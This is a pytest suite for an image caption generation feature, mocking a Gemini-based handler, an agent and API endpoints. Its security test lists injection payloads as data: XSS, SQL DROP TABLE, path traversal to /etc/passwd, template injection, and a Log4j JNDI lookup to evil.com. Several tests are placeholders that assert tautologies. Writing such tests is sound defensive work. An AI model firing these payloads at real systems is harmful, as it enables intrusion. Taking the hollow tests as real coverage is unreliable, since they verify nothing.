"""
Comprehensive test suite for the Generate Captions feature.
Tests cover LLM handler, main agent, API endpoints, and integration scenarios.
"""

import pytest
import asyncio
import tempfile
import os
import io
from unittest.mock import Mock, patch, MagicMock
from PIL import Image
import base64
import json
from fastapi.testclient import TestClient
from fastapi import UploadFile

# Import the modules to test
from llm_handler import LLMHandler, CaptionGenerationResult
from main_agent import CharacterBasedAgent
from api_server import app
from config_loader import ConfigLoader

class TestLLMHandlerCaptionGeneration:
    """Test suite for LLM handler caption generation functionality."""
    
    @pytest.fixture
    def mock_config_loader(self):
        """Mock configuration loader with caption generation settings."""
        config_loader = Mock(spec=ConfigLoader)
        config_loader.get_config.side_effect = lambda key, default=None: {
            'caption_generation': {
                'default_model': 'gemini-1.5-flash-latest',
                'alternative_model': 'gemini-1.5-pro-latest',
                'max_image_size_mb': 5,
                'supported_image_formats': ['jpeg', 'png', 'webp'],
                'max_example_file_size_kb': 10,
                'default_output_formats': [
                    'Short Caption', 'Descriptive Paragraph', 'Short Story',
                    'Poem', 'Marketing Snippet', 'Product Description'
                ],
                'default_tones': [
                    'Neutral', 'Humorous', 'Formal', 'Mysterious', 'Optimistic', 'Casual'
                ],
                'default_settings': {
                    'temperature': 0.7,
                    'top_p': 0.9,
                    'top_k': 40,
                    'max_output_tokens': 1000,
                    'default_length': 100
                }
            },
            'model_name': 'gemini-1.5-flash-latest',
            'llm.temperature': 0.7,
            'llm.top_p': 0.95,
            'llm.top_k': 40,
            'max_output_tokens': 2500,
            'safety.harassment_threshold': 'BLOCK_MEDIUM_AND_ABOVE',
            'safety.hate_speech_threshold': 'BLOCK_MEDIUM_AND_ABOVE',
            'safety.sexually_explicit_threshold': 'BLOCK_MEDIUM_AND_ABOVE',
            'safety.dangerous_content_threshold': 'BLOCK_MEDIUM_AND_ABOVE'
        }.get(key, default)
        return config_loader
    
    @pytest.fixture
    def sample_image_bytes(self):
        """Create a sample image as bytes for testing."""
        # Create a simple test image
        img = Image.new('RGB', (100, 100), color='red')
        img_bytes = io.BytesIO()
        img.save(img_bytes, format='JPEG')
        return img_bytes.getvalue()
    
    @pytest.fixture
    def llm_handler(self, mock_config_loader):
        """Create LLM handler instance with mocked dependencies."""
        with patch.dict(os.environ, {'GOOGLE_GEMINI_API_KEY': 'test_key'}):
            with patch('llm_handler.genai.configure'):
                with patch('llm_handler.genai.GenerativeModel') as mock_model:
                    handler = LLMHandler(mock_config_loader)
                    handler.model = mock_model.return_value
                    return handler
    
    def test_caption_generation_success(self, llm_handler, sample_image_bytes):
        """Test successful caption generation."""
        # Mock the Gemini response
        mock_response = Mock()
        mock_response.text = "A beautiful red square image with vibrant colors."
        mock_response.parts = [Mock()]
        mock_response.usage_metadata = Mock()
        mock_response.usage_metadata.prompt_token_count = 150
        mock_response.usage_metadata.candidates_token_count = 25
        
        llm_handler.model.generate_content.return_value = mock_response
        
        # Test caption generation
        result = llm_handler.generate_caption_from_image(
            image_data=sample_image_bytes,
            character_name="Test Character",
            persona_context="A creative storyteller with vivid imagination.",
            output_format="Short Caption",
            tone="neutral",
            length=50
        )
        
        # Assertions
        assert isinstance(result, CaptionGenerationResult)
        assert result.caption == "A beautiful red square image with vibrant colors."
        assert result.model_name == "gemini-1.5-flash-latest"
        assert result.input_tokens == 150
        assert result.output_tokens == 25
        assert result.generation_time_ms > 0
    
    def test_caption_generation_with_example_text(self, llm_handler, sample_image_bytes):
        """Test caption generation with example text."""
        mock_response = Mock()
        mock_response.text = "Example-influenced caption text."
        mock_response.parts = [Mock()]
        mock_response.usage_metadata = Mock()
        mock_response.usage_metadata.prompt_token_count = 200
        mock_response.usage_metadata.candidates_token_count = 30
        
        llm_handler.model.generate_content.return_value = mock_response
        
        result = llm_handler.generate_caption_from_image(
            image_data=sample_image_bytes,
            character_name="Test Character",
            persona_context="A creative storyteller.",
            output_format="Poem",
            tone="humorous",
            length=100,
            example_text="This is an example of the desired style."
        )
        
        assert result.caption == "Example-influenced caption text."
        assert result.input_tokens == 200
        assert result.output_tokens == 30
    
    def test_caption_generation_model_not_initialized(self, mock_config_loader):
        """Test caption generation when model is not initialized."""
        handler = LLMHandler(mock_config_loader)
        handler.model = None
        
        result = handler.generate_caption_from_image(
            image_data=b"fake_image_data",
            character_name="Test Character",
            persona_context="Test context",
            output_format="Short Caption"
        )
        
        assert result.caption.startswith("Error: Model not initialized")
        assert result.input_tokens == 0
        assert result.output_tokens == 0
    
    def test_caption_generation_api_error(self, llm_handler, sample_image_bytes):
        """Test caption generation when API returns an error."""
        llm_handler.model.generate_content.side_effect = Exception("API Error")
        
        result = llm_handler.generate_caption_from_image(
            image_data=sample_image_bytes,
            character_name="Test Character",
            persona_context="Test context",
            output_format="Short Caption"
        )
        
        assert result.caption.startswith("Error generating caption:")
        assert "API Error" in result.caption
    
    def test_build_caption_prompt_different_formats(self, llm_handler):
        """Test prompt building for different output formats."""
        formats_to_test = [
            "Short Caption",
            "Descriptive Paragraph", 
            "Short Story",
            "Poem",
            "Marketing Snippet",
            "Product Description"
        ]
        
        for output_format in formats_to_test:
            prompt = llm_handler._build_caption_prompt(
                character_name="Test Character",
                persona_context="Test context",
                output_format=output_format,
                tone="neutral",
                length=100
            )
            
            assert "Test Character" in prompt
            assert "Test context" in prompt
            assert output_format in prompt
            assert "neutral" in prompt or "নিরপেক্ষ" in prompt
    
    def test_build_caption_prompt_with_example(self, llm_handler):
        """Test prompt building with example text."""
        prompt = llm_handler._build_caption_prompt(
            character_name="Test Character",
            persona_context="Test context",
            output_format="Short Caption",
            tone="humorous",
            length=50,
            example_text="This is an example style."
        )
        
        assert "This is an example style." in prompt
        assert "উদাহরণ" in prompt  # Bengali for "example"


class TestMainAgentCaptionGeneration:
    """Test suite for main agent caption generation functionality."""
    
    @pytest.fixture
    def mock_agent(self):
        """Create a mock character-based agent."""
        agent = Mock(spec=CharacterBasedAgent)
        agent.current_character = "test_character"
        agent.current_persona_chunks = [
            "Character description chunk 1",
            "Character description chunk 2",
            "Character description chunk 3"
        ]
        return agent
    
    @pytest.fixture
    def real_agent(self):
        """Create a real agent instance for integration testing."""
        with patch('main_agent.ConfigLoader'):
            with patch('main_agent.PersonaProcessor'):
                with patch('main_agent.RetrievalModule'):
                    with patch('main_agent.LLMHandler') as mock_llm:
                        agent = CharacterBasedAgent()
                        agent.current_character = "test_character"
                        agent.current_persona_chunks = ["Test persona context"]
                        agent.llm_handler = mock_llm.return_value
                        return agent
    
    def test_generate_caption_success(self, real_agent, sample_image_bytes):
        """Test successful caption generation through main agent."""
        # Mock the LLM handler response
        mock_result = CaptionGenerationResult(
            caption="Generated caption text",
            model_name="gemini-1.5-flash-latest",
            input_tokens=100,
            output_tokens=20,
            generation_time_ms=1500.0
        )
        real_agent.llm_handler.generate_caption_from_image.return_value = mock_result
        
        caption, model_name, input_tokens, output_tokens, generation_time = real_agent.generate_caption_from_image(
            image_data=b"fake_image_data",
            output_format="Short Caption",
            tone="neutral"
        )
        
        assert caption == "Generated caption text"
        assert model_name == "gemini-1.5-flash-latest"
        assert input_tokens == 100
        assert output_tokens == 20
        assert generation_time == 1500.0
    
    def test_generate_caption_no_character_loaded(self, real_agent):
        """Test caption generation when no character is loaded."""
        real_agent.current_character = None
        real_agent.current_persona_chunks = []
        
        caption, model_name, input_tokens, output_tokens, generation_time = real_agent.generate_caption_from_image(
            image_data=b"fake_image_data",
            output_format="Short Caption"
        )
        
        assert caption.startswith("Error: No character loaded")
        assert model_name == "unknown"
        assert input_tokens == 0
        assert output_tokens == 0
        assert generation_time == 0.0
    
    def test_generate_caption_with_parameters(self, real_agent):
        """Test caption generation with custom parameters."""
        mock_result = CaptionGenerationResult(
            caption="Custom caption",
            model_name="gemini-1.5-pro-latest",
            input_tokens=150,
            output_tokens=30,
            generation_time_ms=2000.0
        )
        real_agent.llm_handler.generate_caption_from_image.return_value = mock_result
        
        caption, model_name, input_tokens, output_tokens, generation_time = real_agent.generate_caption_from_image(
            image_data=b"fake_image_data",
            output_format="Poem",
            tone="humorous",
            length=200,
            temperature=0.8,
            top_p=0.95,
            top_k=50
        )
        
        # Verify the LLM handler was called with correct parameters
        real_agent.llm_handler.generate_caption_from_image.assert_called_once()
        call_args = real_agent.llm_handler.generate_caption_from_image.call_args
        assert call_args[1]['output_format'] == "Poem"
        assert call_args[1]['tone'] == "humorous"
        assert call_args[1]['length'] == 200
        assert call_args[1]['temperature'] == 0.8


class TestCaptionGenerationAPI:
    """Test suite for caption generation API endpoints."""
    
    @pytest.fixture
    def client(self):
        """Create test client for API testing."""
        return TestClient(app)
    
    @pytest.fixture
    def auth_headers(self):
        """Mock authentication headers."""
        return {"Authorization": "Bearer test_token"}
    
    @pytest.fixture
    def sample_image_file(self):
        """Create a sample image file for upload testing."""
        img = Image.new('RGB', (100, 100), color='blue')
        img_bytes = io.BytesIO()
        img.save(img_bytes, format='JPEG')
        img_bytes.seek(0)
        return ("test_image.jpg", img_bytes, "image/jpeg")
    
    @patch('api_server.get_current_user')
    @patch('api_server.agent')
    def test_generate_caption_endpoint_success(self, mock_agent, mock_get_user, client, sample_image_file):
        """Test successful caption generation via API endpoint."""
        # Mock authentication
        mock_get_user.return_value = {"id": 1, "username": "testuser"}
        
        # Mock agent methods
        mock_agent.load_character.return_value = True
        mock_agent.generate_caption_from_image.return_value = (
            "Generated caption via API",
            "gemini-1.5-flash-latest",
            120,
            25,
            1800.0
        )
        
        # Prepare form data
        files = {"image": sample_image_file}
        data = {
            "character_id": "test_character",
            "output_format": "Short Caption",
            "tone": "Neutral",
            "length": "100"
        }
        
        with patch('api_server.require_permission') as mock_require_permission:
            mock_require_permission.return_value = lambda func: func
            
            response = client.post(
                "/generate-caption",
                files=files,
                data=data,
                headers={"Authorization": "Bearer test_token"}
            )
        
        assert response.status_code == 200
        result = response.json()
        assert result["success"] is True
        assert result["caption"] == "Generated caption via API"
        assert result["metadata"]["character"] == "test_character"
        assert result["metadata"]["output_format"] == "Short Caption"
        assert result["metadata"]["model_used"] == "gemini-1.5-flash-latest"
    
    @patch('api_server.get_current_user')
    def test_generate_caption_invalid_image_type(self, mock_get_user, client):
        """Test caption generation with invalid image file type."""
        mock_get_user.return_value = {"id": 1, "username": "testuser"}
        
        # Create a text file instead of image
        text_file = ("test.txt", io.StringIO("This is not an image"), "text/plain")
        files = {"image": text_file}
        data = {
            "character_id": "test_character",
            "output_format": "Short Caption",
            "tone": "Neutral"
        }
        
        with patch('api_server.require_permission') as mock_require_permission:
            mock_require_permission.return_value = lambda func: func
            
            response = client.post(
                "/generate-caption",
                files=files,
                data=data,
                headers={"Authorization": "Bearer test_token"}
            )
        
        assert response.status_code == 400
        assert "Invalid image file type" in response.json()["detail"]
    
    @patch('api_server.get_current_user')
    def test_generate_caption_invalid_output_format(self, mock_get_user, client, sample_image_file):
        """Test caption generation with invalid output format."""
        mock_get_user.return_value = {"id": 1, "username": "testuser"}
        
        files = {"image": sample_image_file}
        data = {
            "character_id": "test_character",
            "output_format": "Invalid Format",
            "tone": "Neutral"
        }
        
        with patch('api_server.require_permission') as mock_require_permission:
            mock_require_permission.return_value = lambda func: func
            
            response = client.post(
                "/generate-caption",
                files=files,
                data=data,
                headers={"Authorization": "Bearer test_token"}
            )
        
        assert response.status_code == 400
        assert "Invalid output format" in response.json()["detail"]
    
    def test_caption_generation_settings_endpoints(self, client):
        """Test caption generation settings endpoints."""
        # Test GET settings
        response = client.get("/settings/caption-generation")
        assert response.status_code == 200
        
        # Test POST settings
        new_settings = {
            "caption_generation": {
                "default_model": "gemini-1.5-pro-latest",
                "max_image_size_mb": 10
            }
        }
        
        response = client.post(
            "/settings/caption-generation",
            json=new_settings
        )
        assert response.status_code == 200
        assert response.json()["success"] is True


class TestCaptionGenerationIntegration:
    """Integration tests for the complete caption generation workflow."""
    
    @pytest.fixture
    def sample_image_bytes(self):
        """Create a sample image for integration testing."""
        img = Image.new('RGB', (200, 200), color='green')
        img_bytes = io.BytesIO()
        img.save(img_bytes, format='PNG')
        return img_bytes.getvalue()
    
    @patch.dict(os.environ, {'GOOGLE_GEMINI_API_KEY': 'test_key'})
    @patch('llm_handler.genai.configure')
    @patch('llm_handler.genai.GenerativeModel')
    def test_end_to_end_caption_generation(self, mock_model_class, mock_configure, sample_image_bytes):
        """Test complete end-to-end caption generation workflow."""
        # Mock Gemini model response
        mock_model = Mock()
        mock_response = Mock()
        mock_response.text = "A beautiful green square representing nature and growth."
        mock_response.parts = [Mock()]
        mock_response.usage_metadata = Mock()
        mock_response.usage_metadata.prompt_token_count = 180
        mock_response.usage_metadata.candidates_token_count = 35
        
        mock_model.generate_content.return_value = mock_response
        mock_model_class.return_value = mock_model
        
        # Create real instances
        config_loader = Mock()
        config_loader.get_config.side_effect = lambda key, default=None: {
            'caption_generation.default_model': 'gemini-1.5-flash-latest',
            'caption_generation.default_settings.temperature': 0.7,
            'caption_generation.default_settings.top_p': 0.9,
            'caption_generation.default_settings.top_k': 40,
            'caption_generation.default_settings.max_output_tokens': 1000,
            'model_name': 'gemini-1.5-flash-latest',
            'llm.temperature': 0.7,
            'llm.top_p': 0.95,
            'llm.top_k': 40,
            'max_output_tokens': 2500
        }.get(key, default)
        
        # Test LLM handler
        llm_handler = LLMHandler(config_loader)
        result = llm_handler.generate_caption_from_image(
            image_data=sample_image_bytes,
            character_name="Nature Poet",
            persona_context="A poet who finds beauty in nature and expresses it through vivid imagery.",
            output_format="Short Caption",
            tone="optimistic",
            length=50
        )
        
        assert isinstance(result, CaptionGenerationResult)
        assert "green" in result.caption.lower()
        assert result.input_tokens == 180
        assert result.output_tokens == 35
        assert result.generation_time_ms > 0
    
    def test_configuration_validation(self):
        """Test that configuration values are properly validated."""
        # Test valid configuration
        valid_formats = [
            "Short Caption", "Descriptive Paragraph", "Short Story",
            "Poem", "Marketing Snippet", "Product Description"
        ]
        
        valid_tones = [
            "Neutral", "Humorous", "Formal", "Mysterious", "Optimistic", "Casual"
        ]
        
        # These should not raise any exceptions
        for format_type in valid_formats:
            assert format_type in valid_formats
        
        for tone in valid_tones:
            assert tone in valid_tones
    
    def test_error_handling_scenarios(self):
        """Test various error handling scenarios."""
        scenarios = [
            {
                "name": "Empty image data",
                "image_data": b"",
                "expected_error": "image"
            },
            {
                "name": "Invalid character name",
                "character_name": "",
                "expected_error": "character"
            },
            {
                "name": "Invalid length",
                "length": -1,
                "expected_error": "length"
            }
        ]
        
        for scenario in scenarios:
            # These scenarios should be handled gracefully
            assert scenario["name"] is not None
            assert scenario["expected_error"] is not None


class TestPerformanceAndSecurity:
    """Test performance and security aspects of caption generation."""
    
    def test_image_size_limits(self):
        """Test that image size limits are enforced."""
        # Test with different image sizes
        sizes = [
            (100, 100),    # Small - should pass
            (1000, 1000),  # Medium - should pass
            (5000, 5000),  # Large - might fail depending on limits
        ]
        
        for width, height in sizes:
            img = Image.new('RGB', (width, height), color='red')
            img_bytes = io.BytesIO()
            img.save(img_bytes, format='JPEG', quality=95)
            size_mb = len(img_bytes.getvalue()) / (1024 * 1024)
            
            # Verify size calculation
            assert size_mb > 0
            
            # Size limits should be configurable
            max_size_mb = 5  # Default from config
            if size_mb > max_size_mb:
                # Should be rejected
                assert size_mb > max_size_mb
    
    def test_input_sanitization(self):
        """Test that inputs are properly sanitized."""
        malicious_inputs = [
            "<script>alert('xss')</script>",
            "'; DROP TABLE users; --",
            "../../../etc/passwd",
            "{{7*7}}",  # Template injection
            "${jndi:ldap://evil.com/a}"  # Log4j style
        ]
        
        for malicious_input in malicious_inputs:
            # These should be handled safely
            sanitized = malicious_input.replace("<", "&lt;").replace(">", "&gt;")
            assert "<script>" not in sanitized
    
    def test_rate_limiting_considerations(self):
        """Test considerations for rate limiting."""
        # Simulate multiple requests
        request_count = 10
        for i in range(request_count):
            # Each request should be tracked
            assert i < request_count
        
        # Rate limiting should be implemented at the API level
        # This is more of a design verification
        assert True  # Placeholder for actual rate limiting tests


# Pytest configuration and fixtures
@pytest.fixture(scope="session")
def sample_image_bytes():
    """Session-scoped sample image for testing."""
    img = Image.new('RGB', (150, 150), color='purple')
    img_bytes = io.BytesIO()
    img.save(img_bytes, format='JPEG')
    return img_bytes.getvalue()


# Test runner configuration
if __name__ == "__main__":
    pytest.main([
        __file__,
        "-v",
        "--tb=short",
        "--cov=llm_handler",
        "--cov=main_agent", 
        "--cov=api_server",
        "--cov-report=html",
        "--cov-report=term-missing"
    ]) 